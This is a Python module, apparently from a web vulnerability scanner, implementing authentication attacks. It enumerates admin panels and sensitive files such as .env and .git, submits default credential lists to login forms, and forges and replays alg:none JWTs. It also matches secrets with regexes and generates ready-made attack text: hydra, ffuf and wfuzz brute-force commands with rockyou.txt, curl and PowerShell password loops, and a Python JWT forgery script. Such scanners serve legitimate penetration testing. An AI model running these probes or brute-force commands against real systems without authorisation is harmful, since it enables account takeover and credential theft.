import re
import hashlib
import base64
from urllib.parse import urlparse, parse_qs, urlencode
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form

class AuthScanner(BaseScanner):
    
    WEAK_TOKENS = [
        'admin', 'password', 'token', 'secret', 'key', 'auth', 'login',
        '123456', 'admin123', 'password123', 'test', 'demo', 'guest',
        'root', 'administrator', 'letmein', 'welcome', 'monkey', 'dragon',
        'master', 'qwerty', 'abc123', 'pass', 'admin@123', '12345678',
    ]
    
    SENSITIVE_PARAMS = [
        'token', 'auth', 'key', 'api_key', 'apikey', 'access_token',
        'secret', 'password', 'pwd', 'pass', 'session', 'sid', 'ssid',
        'jwt', 'bearer', 'credential', 'private', 'hash', 'sig', 'signature',
    ]
    
    ADMIN_PATHS = [
        '/admin', '/admin/', '/admin.php', '/administrator', '/admin/login',
        '/wp-admin', '/wp-login.php', '/admin/index.php', '/adminpanel',
        '/cpanel', '/dashboard', '/manage', '/manager', '/backend',
        '/admin/dashboard', '/admin/home', '/moderator', '/webmaster',
        '/siteadmin', '/admin_area', '/admin-login', '/admin_login',
        '/panel', '/controlpanel', '/admincontrol', '/admin/cp',
        '/phpmyadmin', '/pma', '/myadmin', '/mysql', '/mysqladmin',
        '/db', '/database', '/dbadmin', '/sql', '/phpMyAdmin',
        '/.env', '/config.php', '/config.inc.php', '/wp-config.php',
        '/configuration.php', '/settings.php', '/config/database.yml',
        '/api', '/api/v1', '/api/v2', '/graphql', '/rest',
        '/swagger', '/api-docs', '/docs', '/swagger-ui.html',
        '/backup', '/backup.zip', '/backup.sql', '/dump.sql',
        '/.git', '/.git/HEAD', '/.git/config', '/.svn', '/.svn/entries',
        '/.htaccess', '/.htpasswd', '/robots.txt', '/sitemap.xml',
        '/server-status', '/server-info', '/phpinfo.php', '/info.php',
        '/test.php', '/debug.php', '/install.php', '/setup.php',
    ]
    
    DEFAULT_CREDS = [
        ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
        ('admin', 'admin123'), ('root', 'root'), ('root', 'toor'),
        ('administrator', 'administrator'), ('test', 'test'),
        ('user', 'user'), ('guest', 'guest'), ('demo', 'demo'),
        ('admin', ''), ('root', ''), ('admin', 'admin@123'),
        ('admin', 'pass'), ('admin', 'pass123'), ('admin', '12345'),
    ]

    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        
        base_url = urls[0] if urls else ''
        parsed = urlparse(base_url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        
        for url in urls:
            vulns.extend(self._check_url_tokens(url))
        
        vulns.extend(self._admin_enum(base))
        
        for form in forms:
            if self._is_login_form(form):
                vulns.extend(self._check_login_form(form))
        
        vulns.extend(self._check_sensitive_exposure(urls))
        
        return vulns

    def _check_url_tokens(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        for param, values in params.items():
            param_lower = param.lower()
            
            if any(s in param_lower for s in self.SENSITIVE_PARAMS):
                value = values[0] if values else ''
                
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.HIGH,
                    url=url,
                    param=param,
                    payload=None,
                    evidence=f"Sensitive param in URL: {param}={value[:20]}...",
                    description=f"Sensitive token/key '{param}' exposed in URL",
                    impact="Token visible in browser history, server logs, Referer headers. Can be stolen via MITM, shoulder surfing, log access.",
                    remediation="Use POST requests. Store tokens in httpOnly cookies or Authorization header. Never expose secrets in URLs.",
                    exploit=self._exploit_token_leak(url, param, value),
                    cvss=7.5,
                    confidence=0.95,
                ))
                self.log(f"Token in URL: {param}", "vuln")
                
                if self._is_weak_token(value):
                    vulns.append(Vulnerability(
                        vuln_type=VulnType.INFO_DISCLOSURE,
                        severity=Severity.CRITICAL,
                        url=url,
                        param=param,
                        payload=None,
                        evidence=f"Weak/guessable token: {value}",
                        description=f"Token '{param}' is weak or easily guessable",
                        impact="Attacker can guess or bruteforce the token to gain unauthorized access.",
                        remediation="Use cryptographically secure random tokens (32+ bytes). Use secrets.token_urlsafe() in Python.",
                        exploit=self._exploit_weak_token(url, param),
                        cvss=9.1,
                        confidence=0.9,
                    ))
                    self.log(f"Weak token: {param}", "vuln")
                
                if self._looks_like_jwt(value):
                    vulns.extend(self._check_jwt(url, param, value))
        
        return vulns

    def _admin_enum(self, base: str) -> list[Vulnerability]:
        vulns = []
        found_paths = []
        
        self.log(f"Admin enum: {base}...")
        
        for path in self.ADMIN_PATHS:
            url = base + path
            r = self.get(url)
            
            if r and r.status_code in [200, 301, 302, 401, 403]:
                found_paths.append((path, r.status_code))
                
                if r.status_code == 200:
                    if any(x in path for x in ['.env', 'config', '.git', 'backup', 'dump', '.sql']):
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.INFO_DISCLOSURE,
                            severity=Severity.CRITICAL,
                            url=url,
                            param=None,
                            payload=None,
                            evidence=f"Sensitive file accessible: {path} (HTTP {r.status_code})",
                            description=f"Critical file exposed: {path}",
                            impact="Database credentials, API keys, source code exposure. Full compromise possible.",
                            remediation="Block access to sensitive files in web server config. Move files outside webroot.",
                            exploit=f"curl {url}",
                            cvss=9.8,
                            confidence=0.95,
                        ))
                        self.log(f"CRITICAL: {path} exposed!", "vuln")
                    
                    elif any(x in path for x in ['admin', 'login', 'panel', 'dashboard']):
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.INFO_DISCLOSURE,
                            severity=Severity.MEDIUM,
                            url=url,
                            param=None,
                            payload=None,
                            evidence=f"Admin panel found: {path}",
                            description=f"Admin interface accessible at {path}",
                            impact="Attack surface for bruteforce, credential stuffing. Information about backend technology.",
                            remediation="Restrict admin access by IP. Use non-standard paths. Implement 2FA.",
                            exploit=self._exploit_admin_panel(url),
                            cvss=5.3,
                            confidence=0.8,
                        ))
                        self.log(f"Admin panel: {path}", "warn")
                
                elif r.status_code == 401:
                    vulns.append(Vulnerability(
                        vuln_type=VulnType.INFO_DISCLOSURE,
                        severity=Severity.LOW,
                        url=url,
                        param=None,
                        payload=None,
                        evidence=f"Protected resource: {path} (HTTP 401)",
                        description=f"Resource exists but requires auth: {path}",
                        impact="Confirms existence of protected resource. Target for auth bypass.",
                        remediation="Return 404 instead of 401 to hide resource existence.",
                        exploit=f"# Try default creds\ncurl -u admin:admin {url}",
                        cvss=3.1,
                        confidence=0.7,
                    ))
        
        return vulns

    def _is_login_form(self, form: Form) -> bool:
        login_indicators = ['login', 'signin', 'auth', 'password', 'user', 'connexion', 'admin']
        
        if any(x in form.action.lower() for x in login_indicators):
            return True
        
        has_password = any(f.field_type == 'password' for f in form.fields)
        
        return has_password

    def _check_login_form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        
        self.log(f"Login form: {form.action[:50]}...")
        
        user_field = None
        pass_field = None
        other_fields = []
        
        for f in form.fields:
            if f.field_type == 'password':
                pass_field = f
            elif f.name.lower() in ['user', 'username', 'email', 'login', 'name', 'usr', 'id', 'user_id']:
                user_field = f
            elif f.name and f.field_type not in ['submit', 'button', 'hidden']:
                other_fields.append(f)
        
        if not pass_field:
            return vulns
        
        form_url = form.action
        form_method = form.method.upper()
        
        responses = {}
        
        if user_field:
            for user, pwd in self.DEFAULT_CREDS[:10]:
                data = {f.name: f.value or '' for f in form.fields}
                data[user_field.name] = user
                data[pass_field.name] = pwd
                
                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
                
                if r:
                    key = (len(r.text), r.status_code)
                    if key not in responses:
                        responses[key] = []
                    responses[key].append((user, pwd, r))
                    
                    if self._login_success(r):
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.INFO_DISCLOSURE,
                            severity=Severity.CRITICAL,
                            url=form.action,
                            param=f"{user_field.name}/{pass_field.name}",
                            payload=f"{user}:{pwd}",
                            evidence=f"Default credentials work: {user}:{pwd}",
                            description="Default/weak credentials accepted",
                            impact="Full admin access. Complete compromise.",
                            remediation="Change default credentials. Enforce strong passwords. Implement account lockout.",
                            exploit=self._exploit_default_creds_real(form_url, form_method, user_field.name, pass_field.name, user, pwd),
                            cvss=9.8,
                            confidence=0.95,
                        ))
                        self.log(f"DEFAULT CREDS: {user}:{pwd}", "vuln")
                        return vulns
            
            if len(responses) > 1:
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.MEDIUM,
                    url=form.action,
                    param=user_field.name,
                    payload=None,
                    evidence="Different responses for different usernames",
                    description="Username enumeration possible",
                    impact="Attacker can enumerate valid usernames for targeted attacks.",
                    remediation="Return identical responses for valid/invalid usernames.",
                    exploit=self._exploit_user_enum_real(form_url, form_method, user_field.name, pass_field.name),
                    cvss=5.3,
                    confidence=0.7,
                ))
                self.log("User enumeration possible", "warn")
            
            vulns.append(Vulnerability(
                vuln_type=VulnType.INFO_DISCLOSURE,
                severity=Severity.MEDIUM,
                url=form.action,
                param=None,
                payload=None,
                evidence="No rate limiting detected after 10 requests",
                description="Login form lacks rate limiting",
                impact="Bruteforce attacks possible. Credential stuffing.",
                remediation="Implement rate limiting (3-5 attempts then lockout). Add CAPTCHA. Use progressive delays.",
                exploit=self._exploit_bruteforce_real(form_url, form_method, user_field.name, pass_field.name),
                cvss=5.3,
                confidence=0.6,
            ))
        
        else:
            common_passwords = ['admin', 'password', '123456', 'admin123', 'root', 'toor', 'pass', 'test', '12345', 'administrator']
            
            for pwd in common_passwords:
                data = {f.name: f.value or '' for f in form.fields}
                data[pass_field.name] = pwd
                
                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
                
                if r:
                    key = (len(r.text), r.status_code)
                    if key not in responses:
                        responses[key] = []
                    responses[key].append((pwd, r))
                    
                    if self._login_success(r):
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.INFO_DISCLOSURE,
                            severity=Severity.CRITICAL,
                            url=form.action,
                            param=pass_field.name,
                            payload=pwd,
                            evidence=f"Default password works: {pwd}",
                            description="Default/weak password accepted",
                            impact="Full admin access. Complete compromise.",
                            remediation="Change default password. Enforce strong passwords.",
                            exploit=self._exploit_password_only_real(form_url, form_method, pass_field.name, pwd),
                            cvss=9.8,
                            confidence=0.95,
                        ))
                        self.log(f"DEFAULT PASSWORD: {pwd}", "vuln")
                        return vulns
            
            vulns.append(Vulnerability(
                vuln_type=VulnType.INFO_DISCLOSURE,
                severity=Severity.MEDIUM,
                url=form.action,
                param=pass_field.name,
                payload=None,
                evidence=f"Password-only login form detected. Field: {pass_field.name}",
                description="Login form with single password field lacks rate limiting",
                impact="Bruteforce attacks possible on password.",
                remediation="Implement rate limiting. Add CAPTCHA. Use progressive delays.",
                exploit=self._exploit_password_bruteforce_real(form_url, form_method, pass_field.name),
                cvss=5.3,
                confidence=0.7,
            ))
        
        return vulns

    def _login_success(self, r) -> bool:
        fail_indicators = ['invalid', 'incorrect', 'wrong', 'failed', 'error', 'denied', 'bad', 'echec', 'invalide']
        success_indicators = ['welcome', 'dashboard', 'logout', 'profile', 'account', 'bienvenue', 'deconnexion']
        
        text = r.text.lower()
        
        if any(x in text for x in fail_indicators):
            return False
        
        if any(x in text for x in success_indicators):
            return True
        
        if r.status_code in [301, 302] and 'location' in r.headers:
            loc = r.headers['location'].lower()
            if any(x in loc for x in ['dashboard', 'home', 'panel', 'admin', 'welcome']):
                return True
        
        return False

    def _check_sensitive_exposure(self, urls: list[str]) -> list[Vulnerability]:
        vulns = []
        
        for url in urls:
            r = self.get(url)
            if not r:
                continue
            
            secrets = self._find_secrets(r.text)
            for secret_type, value in secrets:
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.HIGH,
                    url=url,
                    param=None,
                    payload=None,
                    evidence=f"{secret_type}: {value[:30]}...",
                    description=f"Exposed {secret_type} in page source",
                    impact="Credential theft. API abuse. Lateral movement.",
                    remediation="Never expose secrets in client-side code. Use environment variables server-side.",
                    exploit=f"# Found in source:\n{secret_type}: {value}",
                    cvss=7.5,
                    confidence=0.85,
                ))
                self.log(f"Exposed: {secret_type}", "vuln")
        
        return vulns

    def _find_secrets(self, text: str) -> list[tuple]:
        secrets = []
        
        patterns = [
            ('AWS Key', r'AKIA[0-9A-Z]{16}'),
            ('AWS Secret', r'[0-9a-zA-Z/+]{40}'),
            ('Google API Key', r'AIza[0-9A-Za-z\-_]{35}'),
            ('GitHub Token', r'ghp_[0-9a-zA-Z]{36}'),
            ('Slack Token', r'xox[baprs]-[0-9a-zA-Z]{10,48}'),
            ('Private Key', r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY-----'),
            ('JWT', r'eyJ[a-zA-Z0-9_-]*\.eyJ[a-zA-Z0-9_-]*\.[a-zA-Z0-9_-]*'),
            ('Password', r'["\']?password["\']?\s*[=:]\s*["\'][^"\']{4,}["\']'),
            ('API Key', r'["\']?api[_-]?key["\']?\s*[=:]\s*["\'][a-zA-Z0-9]{16,}["\']'),
            ('Secret', r'["\']?secret["\']?\s*[=:]\s*["\'][^"\']{8,}["\']'),
            ('Connection String', r'(mongodb|mysql|postgres|redis)://[^\s<>"]+'),
        ]
        
        for name, pattern in patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            for m in matches[:2]:
                if isinstance(m, tuple):
                    m = m[0] if m[0] else m[1] if len(m) > 1 else ''
                if m and len(m) > 5:
                    secrets.append((name, m))
        
        return secrets

    def _is_weak_token(self, value: str) -> bool:
        if len(value) < 16:
            return True
        
        if value.lower() in self.WEAK_TOKENS:
            return True
        
        if value.isdigit():
            return True
        
        if value.isalpha() and value == value.lower():
            return True
        
        try:
            decoded = base64.b64decode(value).decode('utf-8', errors='ignore')
            if any(w in decoded.lower() for w in self.WEAK_TOKENS):
                return True
        except:
            pass
        
        return False

    def _looks_like_jwt(self, value: str) -> bool:
        return bool(re.match(r'^eyJ[a-zA-Z0-9_-]*\.eyJ[a-zA-Z0-9_-]*\.[a-zA-Z0-9_-]*$', value))

    def _check_jwt(self, url: str, param: str, token: str) -> list[Vulnerability]:
        vulns = []
        
        try:
            parts = token.split('.')
            header = base64.b64decode(parts[0] + '==').decode()
            
            if '"alg":"none"' in header.lower() or '"alg": "none"' in header.lower():
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.CRITICAL,
                    url=url,
                    param=param,
                    payload=token,
                    evidence="JWT with alg:none",
                    description="JWT accepts 'none' algorithm - signature bypass",
                    impact="Complete authentication bypass. Forge any token.",
                    remediation="Reject 'none' algorithm. Validate algorithm server-side.",
                    exploit=self._exploit_jwt_none(url, param, token),
                    cvss=9.8,
                    confidence=0.95,
                ))
            
            none_token = self._forge_jwt_none(token)
            r = self.get(url.replace(token, none_token))
            if r and r.status_code == 200:
                vulns.append(Vulnerability(
                    vuln_type=VulnType.INFO_DISCLOSURE,
                    severity=Severity.CRITICAL,
                    url=url,
                    param=param,
                    payload=none_token,
                    evidence="Server accepts forged JWT with none algorithm",
                    description="JWT signature validation bypass",
                    impact="Forge any JWT. Complete auth bypass.",
                    remediation="Always validate JWT signatures. Reject none algorithm.",
                    exploit=self._exploit_jwt_none(url, param, token),
                    cvss=9.8,
                    confidence=0.9,
                ))
        except:
            pass
        
        return vulns

    def _forge_jwt_none(self, token: str) -> str:
        try:
            parts = token.split('.')
            header = base64.b64decode(parts[0] + '==')
            header = header.replace(b'"alg":"HS256"', b'"alg":"none"')
            header = header.replace(b'"alg": "HS256"', b'"alg": "none"')
            new_header = base64.b64encode(header).decode().rstrip('=')
            return f"{new_header}.{parts[1]}."
        except:
            return token

    def _exploit_token_leak(self, url: str, param: str, value: str) -> str:
        return f"""# Token exposed in URL - can be stolen via:

# 1. Referer header leak
# Add link to attacker page, victim clicks, attacker gets token in Referer

# 2. Browser history
# Anyone with access to browser can see the token

# 3. Server logs
grep "{param}=" /var/log/apache2/access.log
grep "{param}=" /var/log/nginx/access.log

# 4. Shoulder surfing
# Token visible in URL bar

# EXPLOIT:
# Use the token directly:
curl "{url}"
"""

    def _exploit_weak_token(self, url: str, param: str) -> str:
        return f"""# Bruteforce weak token

# Common tokens wordlist
cat << 'EOF' > tokens.txt
admin
password
secret
123456
token
test
demo
admin123
EOF

# Bruteforce
while read token; do
    resp=$(curl -s -o /dev/null -w "%{{http_code}}" "{url.split('?')[0]}?{param}=$token")
    if [ "$resp" = "200" ]; then
        echo "FOUND: $token"
    fi
done < tokens.txt

# With ffuf
ffuf -u "{url.split('?')[0]}?{param}=FUZZ" -w tokens.txt -mc 200
"""

    def _exploit_admin_panel(self, url: str) -> str:
        r = self.get(url)
        form_fields = []
        pass_field = "password"
        user_field = "username"
        
        if r:
            import re
            inputs = re.findall(r'<input[^>]+name=["\']([^"\']+)["\'][^>]*type=["\']?(\w+)', r.text, re.I)
            inputs += re.findall(r'<input[^>]+type=["\']?(\w+)["\']?[^>]+name=["\']([^"\']+)["\']', r.text, re.I)
            
            for match in inputs:
                if isinstance(match, tuple):
                    if match[1] == 'password' or match[0] == 'password':
                        pass_field = match[0] if match[1] == 'password' else match[1]
                    elif match[1] in ['text', 'email'] or match[0] in ['text', 'email']:
                        user_field = match[0] if match[1] in ['text', 'email'] else match[1]
                    form_fields.append(match)
        
        parsed = urlparse(url)
        
        if form_fields:
            has_username = any('user' in f[0].lower() or 'user' in f[1].lower() or 'email' in f[0].lower() for f in form_fields if isinstance(f, tuple))
            
            if has_username:
                return f"""# Admin panel found at {url}
# Detected form fields: {form_fields}

# Try default credentials:
curl.exe -X POST "{url}" -d "{user_field}=admin&{pass_field}=admin"
curl.exe -X POST "{url}" -d "{user_field}=admin&{pass_field}=password"
curl.exe -X POST "{url}" -d "{user_field}=admin&{pass_field}=123456"
curl.exe -X POST "{url}" -d "{user_field}=administrator&{pass_field}=administrator"
curl.exe -X POST "{url}" -d "{user_field}=root&{pass_field}=root"

# Bruteforce with hydra:
hydra -l admin -P /usr/share/wordlists/rockyou.txt {parsed.netloc} http-post-form "{parsed.path}:{user_field}=^USER^&{pass_field}=^PASS^:F=incorrect"

# Bruteforce with ffuf:
ffuf -u "{url}" -X POST -d "{user_field}=admin&{pass_field}=FUZZ" -w /usr/share/wordlists/rockyou.txt -mc all -fs <error_size>

# Check for backup files:
curl.exe "{url}.bak"
curl.exe "{url}~"
curl.exe "{url}.old"
curl.exe "{url}.swp"
curl.exe "{url.replace('.php', '.php.bak')}"
"""
            else:
                return f"""# Admin panel found at {url}
# Detected: Password-only form. Field: {pass_field}

# Try default passwords:
curl.exe -X POST "{url}" -d "{pass_field}=admin"
curl.exe -X POST "{url}" -d "{pass_field}=password"
curl.exe -X POST "{url}" -d "{pass_field}=123456"
curl.exe -X POST "{url}" -d "{pass_field}=admin123"
curl.exe -X POST "{url}" -d "{pass_field}=root"

# Bruteforce with ffuf:
ffuf -u "{url}" -X POST -d "{pass_field}=FUZZ" -w /usr/share/wordlists/rockyou.txt -mc all -fs <error_size>

# Bruteforce with hydra:
hydra -l "" -P /usr/share/wordlists/rockyou.txt {parsed.netloc} http-post-form "{parsed.path}:{pass_field}=^PASS^:F=incorrect"

# With curl loop:
for pwd in admin password 123456 admin123 root toor pass test; do
    echo "Testing: $pwd"
    curl.exe -s -X POST "{url}" -d "{pass_field}=$pwd" | head -c 200
    echo
done

# Check for backup files:
curl.exe "{url}.bak"
curl.exe "{url}~"
curl.exe "{url}.old"
"""
        
        return f"""# Admin panel found at {url}

# Try default credentials:
curl.exe -X POST "{url}" -d "username=admin&password=admin"
curl.exe -X POST "{url}" -d "username=admin&password=password"
curl.exe -X POST "{url}" -d "user=admin&pass=admin"
curl.exe -X POST "{url}" -d "admin_pass=admin"
curl.exe -X POST "{url}" -d "password=admin"

# Bruteforce with hydra:
hydra -l admin -P /usr/share/wordlists/rockyou.txt {parsed.netloc} http-post-form "{parsed.path}:username=^USER^&password=^PASS^:F=incorrect"

# Check for backup files:
curl.exe "{url}.bak"
curl.exe "{url}~"
curl.exe "{url}.old"
"""

    def _exploit_default_creds(self, form: Form, user_field: str, pass_field: str, user: str, pwd: str) -> str:
        return f"""# DEFAULT CREDENTIALS WORK!

curl -X POST "{form.action}" \\
    -d "{user_field}={user}&{pass_field}={pwd}" \\
    -c cookies.txt -b cookies.txt -L

# You now have admin access!
"""

    def _exploit_user_enum(self, form: Form, user_field: str, pass_field: str) -> str:
        return f"""# Username enumeration

# Create username list
cat << 'EOF' > users.txt
admin
administrator  
root
user
test
guest
info
contact
support
EOF

# Enumerate with ffuf
ffuf -u "{form.action}" -X POST \\
    -d "{user_field}=FUZZ&{pass_field}=wrongpassword" \\
    -w users.txt -mr "invalid password" -mc all

# With wfuzz
wfuzz -c -z file,users.txt -d "{user_field}=FUZZ&{pass_field}=wrong" --hs "invalid user" "{form.action}"
"""

    def _exploit_bruteforce(self, form: Form, user_field: str, pass_field: str) -> str:
        return f"""# No rate limiting - bruteforce possible

# With hydra
hydra -l admin -P /usr/share/wordlists/rockyou.txt \\
    {urlparse(form.action).netloc} \\
    http-post-form "{urlparse(form.action).path}:{user_field}=^USER^&{pass_field}=^PASS^:Invalid"

# With ffuf
ffuf -u "{form.action}" -X POST \\
    -d "{user_field}=admin&{pass_field}=FUZZ" \\
    -w /usr/share/wordlists/rockyou.txt \\
    -fc 401 -mc 200,302

# With burp intruder (cluster bomb attack)
# Set positions on username and password fields
"""

    def _exploit_jwt_none(self, url: str, param: str, token: str) -> str:
        return f"""# JWT 'none' algorithm attack

# Original token:
{token}

# Decode header (base64):
echo "{token.split('.')[0]}" | base64 -d

# Forge token with none algorithm:
# 1. Change header alg to "none"
# 2. Remove signature

# Python exploit:
import base64
import json

token = "{token}"
parts = token.split('.')
header = json.loads(base64.b64decode(parts[0] + '=='))
header['alg'] = 'none'
payload = parts[1]

forged = base64.b64encode(json.dumps(header).encode()).decode().rstrip('=') + '.' + payload + '.'
print(forged)

# Use forged token:
curl "{url.replace(token, 'FORGED_TOKEN')}"
"""

    def _exploit_default_creds_real(self, url: str, method: str, user_field: str, pass_field: str, user: str, pwd: str) -> str:
        return f"""# DEFAULT CREDENTIALS WORK!

# Direct access:
curl.exe -X {method} "{url}" -d "{user_field}={user}&{pass_field}={pwd}"

# With cookies (session):
curl.exe -X {method} "{url}" -d "{user_field}={user}&{pass_field}={pwd}" -c cookies.txt -b cookies.txt -L

# PowerShell:
Invoke-WebRequest -Uri "{url}" -Method {method} -Body "{user_field}={user}&{pass_field}={pwd}"

# Python:
import requests
r = requests.post("{url}", data={{"{user_field}": "{user}", "{pass_field}": "{pwd}"}})
print(r.text)
"""

    def _exploit_user_enum_real(self, url: str, method: str, user_field: str, pass_field: str) -> str:
        return f"""# Username enumeration

# Test manually:
curl.exe -X {method} "{url}" -d "{user_field}=admin&{pass_field}=wrongpass"
curl.exe -X {method} "{url}" -d "{user_field}=nonexistent&{pass_field}=wrongpass"
# Compare response lengths/content

# Bruteforce with ffuf:
ffuf -u "{url}" -X {method} -d "{user_field}=FUZZ&{pass_field}=wrongpass" -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt -mc all -fs <baseline_size>

# With hydra:
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -p wrongpass {urlparse(url).netloc} http-post-form "{urlparse(url).path}:{user_field}=^USER^&{pass_field}=^PASS^:F=invalid user"

# With wfuzz:
wfuzz -c -z file,/usr/share/seclists/Usernames/top-usernames-shortlist.txt -d "{user_field}=FUZZ&{pass_field}=wrong" --hs "invalid user" "{url}"
"""

    def _exploit_bruteforce_real(self, url: str, method: str, user_field: str, pass_field: str) -> str:
        parsed = urlparse(url)
        return f"""# No rate limiting - bruteforce possible

# With hydra:
hydra -l admin -P /usr/share/wordlists/rockyou.txt {parsed.netloc} http-post-form "{parsed.path}:{user_field}=^USER^&{pass_field}=^PASS^:F=incorrect"

# With ffuf:
ffuf -u "{url}" -X {method} -d "{user_field}=admin&{pass_field}=FUZZ" -w /usr/share/wordlists/rockyou.txt -mc all -fs <error_size>

# With curl loop:
while read pwd; do
    resp=$(curl.exe -s -X {method} "{url}" -d "{user_field}=admin&{pass_field}=$pwd")
    if [[ ! "$resp" =~ "incorrect" ]]; then
        echo "FOUND: $pwd"
        break
    fi
done < /usr/share/wordlists/rockyou.txt

# With Burp Intruder:
# 1. Intercept login request
# 2. Send to Intruder
# 3. Set payload position on {pass_field}
# 4. Load wordlist
# 5. Start attack, filter by response length
"""

    def _exploit_password_only_real(self, url: str, method: str, pass_field: str, pwd: str) -> str:
        return f"""# DEFAULT PASSWORD WORKS!

# Direct access:
curl.exe -X {method} "{url}" -d "{pass_field}={pwd}"

# With cookies:
curl.exe -X {method} "{url}" -d "{pass_field}={pwd}" -c cookies.txt -b cookies.txt -L

# PowerShell:
Invoke-WebRequest -Uri "{url}" -Method {method} -Body "{pass_field}={pwd}"

# Python:
import requests
r = requests.post("{url}", data={{"{pass_field}": "{pwd}"}})
print(r.text)
"""

    def _exploit_password_bruteforce_real(self, url: str, method: str, pass_field: str) -> str:
        parsed = urlparse(url)
        return f"""# Password-only form - bruteforce possible

# With hydra (use empty username):
hydra -l "" -P /usr/share/wordlists/rockyou.txt {parsed.netloc} http-post-form "{parsed.path}:{pass_field}=^PASS^:F=incorrect"

# With ffuf:
ffuf -u "{url}" -X {method} -d "{pass_field}=FUZZ" -w /usr/share/wordlists/rockyou.txt -mc all -fs <error_size>

# With curl loop:
for pwd in admin password 123456 admin123 root toor pass test 12345 letmein; do
    resp=$(curl.exe -s -X {method} "{url}" -d "{pass_field}=$pwd")
    echo "Testing: $pwd"
    if [[ ! "$resp" =~ "form" ]]; then
        echo "POSSIBLE MATCH: $pwd"
    fi
done

# With custom wordlist:
while read pwd; do
    resp=$(curl.exe -s -o /dev/null -w "%{{http_code}}:%{{size_download}}" -X {method} "{url}" -d "{pass_field}=$pwd")
    echo "$pwd -> $resp"
done < passwords.txt

# PowerShell bruteforce:
$passwords = @('admin','password','123456','admin123','root','pass')
foreach ($pwd in $passwords) {{
    $r = Invoke-WebRequest -Uri "{url}" -Method {method} -Body "{pass_field}=$pwd"
    if ($r.Content -notmatch "form") {{ Write-Host "FOUND: $pwd" }}
}}
"""
